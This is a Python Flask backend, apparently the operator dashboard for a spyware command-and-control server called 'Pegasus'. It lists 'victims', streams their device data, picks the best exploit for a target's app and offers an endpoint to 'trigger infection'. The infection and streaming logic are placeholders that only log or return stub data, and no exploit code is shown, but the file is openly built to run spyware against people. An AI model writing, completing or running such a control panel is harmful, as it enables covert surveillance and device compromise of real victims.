#!/usr/bin/env python3
"""
God-Tier Pegasus Dashboard Backend
Deployment page backend for the C2 server
"""

from flask import Flask, render_template, request, jsonify, Response
import sqlite3
import json
import logging
from datetime import datetime
import os
import sys

# Add parent directory to path for imports
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from server.db import DatabaseManager
from server.exploit_db import ExploitDatabase

app = Flask(__name__, template_folder='../web')
app.secret_key = 'pegasus_dashboard_secret_key_2024'

# Initialize database managers
db_manager = DatabaseManager()
exploit_db = ExploitDatabase()

# Setup logging
logging.basicConfig(level=logging.INFO)
logger = logging.getLogger('PegasusDashboard')

@app.route('/')
def dashboard():
    """Main dashboard page"""
    try:
        # Get statistics
        stats = db_manager.get_statistics()
        active_victims = db_manager.get_active_victims()
        exploit_stats = exploit_db.get_exploit_statistics()
        
        return render_template('index.html', 
                             stats=stats,
                             victims=active_victims,
                             exploit_stats=exploit_stats)
        
    except Exception as e:
        logger.error(f"Error loading dashboard: {e}")
        return f"Error loading dashboard: {e}", 500

@app.route('/api/victims')
def api_victims():
    """API endpoint for victims data"""
    try:
        victims = db_manager.get_active_victims()
        return jsonify(victims)
        
    except Exception as e:
        logger.error(f"Error getting victims: {e}")
        return jsonify({"error": str(e)}), 500

@app.route('/api/streams/<device_id>')
def api_streams(device_id):
    """API endpoint for victim streams"""
    try:
        streams = db_manager.get_victim_streams(device_id)
        return jsonify(streams)
        
    except Exception as e:
        logger.error(f"Error getting streams: {e}")
        return jsonify({"error": str(e)}), 500

@app.route('/api/exploits')
def api_exploits():
    """API endpoint for exploits data"""
    try:
        exploits = []
        for exploit_id, exploit in exploit_db.exploits.items():
            exploits.append({
                'id': exploit_id,
                **exploit
            })
        
        return jsonify(exploits)
        
    except Exception as e:
        logger.error(f"Error getting exploits: {e}")
        return jsonify({"error": str(e)}), 500

@app.route('/api/infect', methods=['POST'])
def api_infect():
    """API endpoint to trigger infection"""
    try:
        data = request.get_json()
        target_id = data.get('target_id')
        app_name = data.get('app')
        
        if not target_id or not app_name:
            return jsonify({"error": "Missing target_id or app"}), 400
        
        # Get best exploit for the target app
        best_exploit = exploit_db.get_best_exploit(app_name)
        
        if best_exploit:
            logger.info(f"🎯 Triggering infection for {target_id} using {app_name}")
            
            # Here you would trigger the actual infection
            # For now, we'll just log it
            return jsonify({
                "status": "success",
                "message": f"Infection triggered for {target_id}",
                "exploit_used": best_exploit['name']
            })
        else:
            return jsonify({"error": f"No exploit available for {app_name}"}), 404
            
    except Exception as e:
        logger.error(f"Error triggering infection: {e}")
        return jsonify({"error": str(e)}), 500

@app.route('/api/stream/<device_id>/<stream_type>')
def api_stream(device_id, stream_type):
    """API endpoint for live streaming"""
    try:
        # This would handle live streaming of victim data
        # For now, return a placeholder response
        return jsonify({
            "device_id": device_id,
            "stream_type": stream_type,
            "status": "streaming",
            "data": "Live stream data would be here"
        })
        
    except Exception as e:
        logger.error(f"Error handling stream: {e}")
        return jsonify({"error": str(e)}), 500

@app.route('/api/statistics')
def api_statistics():
    """API endpoint for server statistics"""
    try:
        stats = db_manager.get_statistics()
        exploit_stats = exploit_db.get_exploit_statistics()
        
        return jsonify({
            "database_stats": stats,
            "exploit_stats": exploit_stats,
            "server_uptime": "Running",
            "timestamp": datetime.now().isoformat()
        })
        
    except Exception as e:
        logger.error(f"Error getting statistics: {e}")
        return jsonify({"error": str(e)}), 500

@app.route('/api/exploits/<app_name>')
def api_exploits_by_app(app_name):
    """API endpoint for exploits by app"""
    try:
        exploits = exploit_db.get_exploits_by_app(app_name)
        return jsonify(exploits)
        
    except Exception as e:
        logger.error(f"Error getting exploits by app: {e}")
        return jsonify({"error": str(e)}), 500

@app.route('/api/victim/<device_id>/status', methods=['POST'])
def api_update_victim_status(device_id):
    """API endpoint to update victim status"""
    try:
        data = request.get_json()
        status = data.get('status')
        
        if not status:
            return jsonify({"error": "Missing status"}), 400
        
        success = db_manager.update_victim_status(device_id, status)
        
        if success:
            return jsonify({"status": "success", "message": f"Updated {device_id} to {status}"})
        else:
            return jsonify({"error": "Failed to update status"}), 500
            
    except Exception as e:
        logger.error(f"Error updating victim status: {e}")
        return jsonify({"error": str(e)}), 500

@app.route('/api/cleanup', methods=['POST'])
def api_cleanup():
    """API endpoint for database cleanup"""
    try:
        data = request.get_json()
        days = data.get('days', 30)
        
        # Cleanup old data
        cleaned_streams = db_manager.cleanup_old_data(days)
        cleaned_exploits = exploit_db.cleanup_old_exploits(days)
        
        return jsonify({
            "status": "success",
            "message": f"Cleaned up data older than {days} days",
            "cleaned_streams": cleaned_streams,
            "cleaned_exploits": cleaned_exploits
        })
        
    except Exception as e:
        logger.error(f"Error during cleanup: {e}")
        return jsonify({"error": str(e)}), 500

@app.route('/api/backup', methods=['POST'])
def api_backup():
    """API endpoint for database backup"""
    try:
        backup_path = f"backup_{datetime.now().strftime('%Y%m%d_%H%M%S')}.db"
        success = db_manager.backup_database(backup_path)
        
        if success:
            return jsonify({
                "status": "success",
                "message": f"Database backed up to {backup_path}",
                "backup_path": backup_path
            })
        else:
            return jsonify({"error": "Backup failed"}), 500
            
    except Exception as e:
        logger.error(f"Error during backup: {e}")
        return jsonify({"error": str(e)}), 500

@app.errorhandler(404)
def not_found(error):
    """Handle 404 errors"""
    return jsonify({"error": "Endpoint not found"}), 404

@app.errorhandler(500)
def internal_error(error):
    """Handle 500 errors"""
    return jsonify({"error": "Internal server error"}), 500

if __name__ == '__main__':
    logger.info("🚀 Starting Pegasus Dashboard...")
    app.run(host='0.0.0.0', port=8080, debug=True)